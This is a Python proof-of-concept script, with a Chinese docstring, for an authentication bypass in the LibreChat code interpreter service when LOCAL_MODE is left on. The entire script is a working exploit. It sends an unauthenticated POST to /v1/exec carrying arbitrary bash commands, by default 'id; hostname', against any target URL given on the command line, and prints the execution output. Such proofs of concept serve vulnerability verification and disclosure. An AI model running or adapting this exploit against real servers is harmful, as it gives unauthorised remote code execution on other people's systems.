#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""LibreChat 代码解释器（LibreChat-AI/code-interpreter）LOCAL_MODE 认证绕过验证

用法：
    python poc_librechat_codeapi.py http://TARGET:3112
    python poc_librechat_codeapi.py http://TARGET:3112 "id; hostname; echo API_OK"

说明：
    向 POST /v1/exec 发送一次 {"lang":"bash","code":...} 请求，不带任何
    Authorization / X-API-Key。目标为官方 docker-compose 默认启动
    （LOCAL_MODE 未显式关闭）时，api 服务按 localAuth 放行并返回执行结果。
    依据源码：service/src/service/router.ts:171（POST /exec）。

依赖：Python 3.8+，仅标准库。
"""
import json
import sys
from urllib.request import ProxyHandler, Request, build_opener


def main():
    if len(sys.argv) < 2:
        print("用法: python poc_librechat_codeapi.py http://TARGET:3112 [code]")
        return 2
    base = sys.argv[1].rstrip("/")
    code = sys.argv[2] if len(sys.argv) > 2 else "id; hostname; echo API_OK"
    url = base + "/v1/exec"
    data = json.dumps({"lang": "bash", "code": code}).encode("utf-8")
    req = Request(
        url,
        data=data,
        method="POST",
        headers={
            "Content-Type": "application/json",
            "Accept": "application/json",
        },
    )
    opener = build_opener(ProxyHandler({}))  # 忽略环境变量代理
    try:
        with opener.open(req, timeout=120) as resp:
            body = resp.read().decode("utf-8", "replace")
            print("[+] POST %s -> HTTP %d" % (url, resp.status))
            print("[+] response: %s" % body[:4000])
    except Exception as e:
        print("[-] POST %s failed: %s: %s" % (url, type(e).__name__, e))
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
